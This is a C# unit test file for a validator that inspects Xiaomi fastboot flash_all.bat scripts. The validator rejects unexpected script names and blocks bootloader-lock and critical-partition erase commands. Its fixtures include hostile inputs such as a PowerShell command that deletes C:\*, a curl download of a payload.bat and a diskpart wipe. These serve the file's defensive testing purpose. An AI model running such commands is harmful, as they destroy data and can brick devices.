using System;
using System.IO;
using BSLabTool.UI.Services;
using FluentAssertions;
using Xunit;

namespace BSLabTool.Tests.Unit
{
    public class XiaomiFlashScriptInspectorTests
    {
        [Fact]
        public void Inspect_AcceptsExpectedFlashAllScript_AndReportsHash()
        {
            var result = Inspect("flash_all.bat", @"
@ECHO OFF
fastboot %* flash bootloader images\bootloader.img
fastboot %* flash boot images\boot.img
fastboot %* erase userdata
fastboot %* reboot
");

            result.IsValid.Should().BeTrue();
            result.ScriptName.Should().Be("flash_all.bat");
            result.Sha256.Should().MatchRegex("^[0-9A-F]{64}$");
            result.FastbootCommandCount.Should().BeGreaterThanOrEqualTo(3);
            result.Warnings.Should().Contain(w => w.Contains("userdata", StringComparison.OrdinalIgnoreCase));
        }

        [Theory]
        [InlineData("flash_all_lock.bat")]
        [InlineData("flash_all_except_storage.bat")]
        [InlineData("flash_all_other.bat")]
        public void Inspect_RejectsUnexpectedScriptNames(string name)
        {
            var result = Inspect(name, "fastboot %* flash boot images\\boot.img");

            result.IsValid.Should().BeFalse();
            result.BlockedFindings.Should().NotBeEmpty();
        }

        [Theory]
        [InlineData("fastboot %* oem lock")]
        [InlineData("fastboot %* flashing lock")]
        [InlineData("fastboot %* erase persist")]
        [InlineData("fastboot %* erase modemst1")]
        [InlineData("fastboot %* erase fsg")]
        [InlineData("fastboot %* flash persist images\\persist.img")]
        public void Inspect_RejectsBlockedFastbootCommands(string command)
        {
            var result = Inspect("flash_all.bat", $"@ECHO OFF\nfastboot %* flash boot images\\boot.img\n{command}");

            result.IsValid.Should().BeFalse();
            result.BlockedFindings.Should().Contain(f => f.Contains("critical", StringComparison.OrdinalIgnoreCase));
        }

        [Theory]
        [InlineData("powershell -Command Remove-Item C:\\*")]
        [InlineData("curl https://example.com/payload.bat")]
        [InlineData("diskpart /s wipe.txt")]
        public void Inspect_RejectsShellOrNetworkCommands(string command)
        {
            var result = Inspect("flash_all.bat", $"@ECHO OFF\nfastboot %* flash boot images\\boot.img\n{command}");

            result.IsValid.Should().BeFalse();
            result.BlockedFindings.Should().Contain(f => f.Contains("shell/network", StringComparison.OrdinalIgnoreCase));
        }

        [Fact]
        public void Inspect_RejectsScriptWithoutFastbootCommands()
        {
            var result = Inspect("flash_all.bat", "@ECHO OFF\necho nothing to do\npause");

            result.IsValid.Should().BeFalse();
            result.BlockedFindings.Should().Contain(f => f.Contains("No fastboot", StringComparison.OrdinalIgnoreCase));
        }

        [Fact]
        public void Inspect_RejectsMissingFile()
        {
            string path = Path.Combine(Path.GetTempPath(), $"missing-{Guid.NewGuid():N}", "flash_all.bat");

            var result = XiaomiFlashScriptInspector.Inspect(path);

            result.IsValid.Should().BeFalse();
            result.BlockedFindings.Should().Contain("Script file does not exist.");
        }

        [Fact]
        public void Inspect_IgnoresEchoedWords_ButStillBlocksRealCommands()
        {
            var result = Inspect("flash_all.bat", @"
@ECHO OFF
echo This message mentions powershell and https://example.com but is not run
fastboot %* flash boot images\boot.img
");

            result.IsValid.Should().BeTrue();
        }

        private static XiaomiFlashScriptInspection Inspect(string name, string content)
        {
            string directory = Path.Combine(Path.GetTempPath(), $"bslab-xiaomi-{Guid.NewGuid():N}");
            Directory.CreateDirectory(directory);
            string path = Path.Combine(directory, name);
            File.WriteAllText(path, content);
            try
            {
                return XiaomiFlashScriptInspector.Inspect(path);
            }
            finally
            {
                Directory.Delete(directory, recursive: true);
            }
        }
    }
}
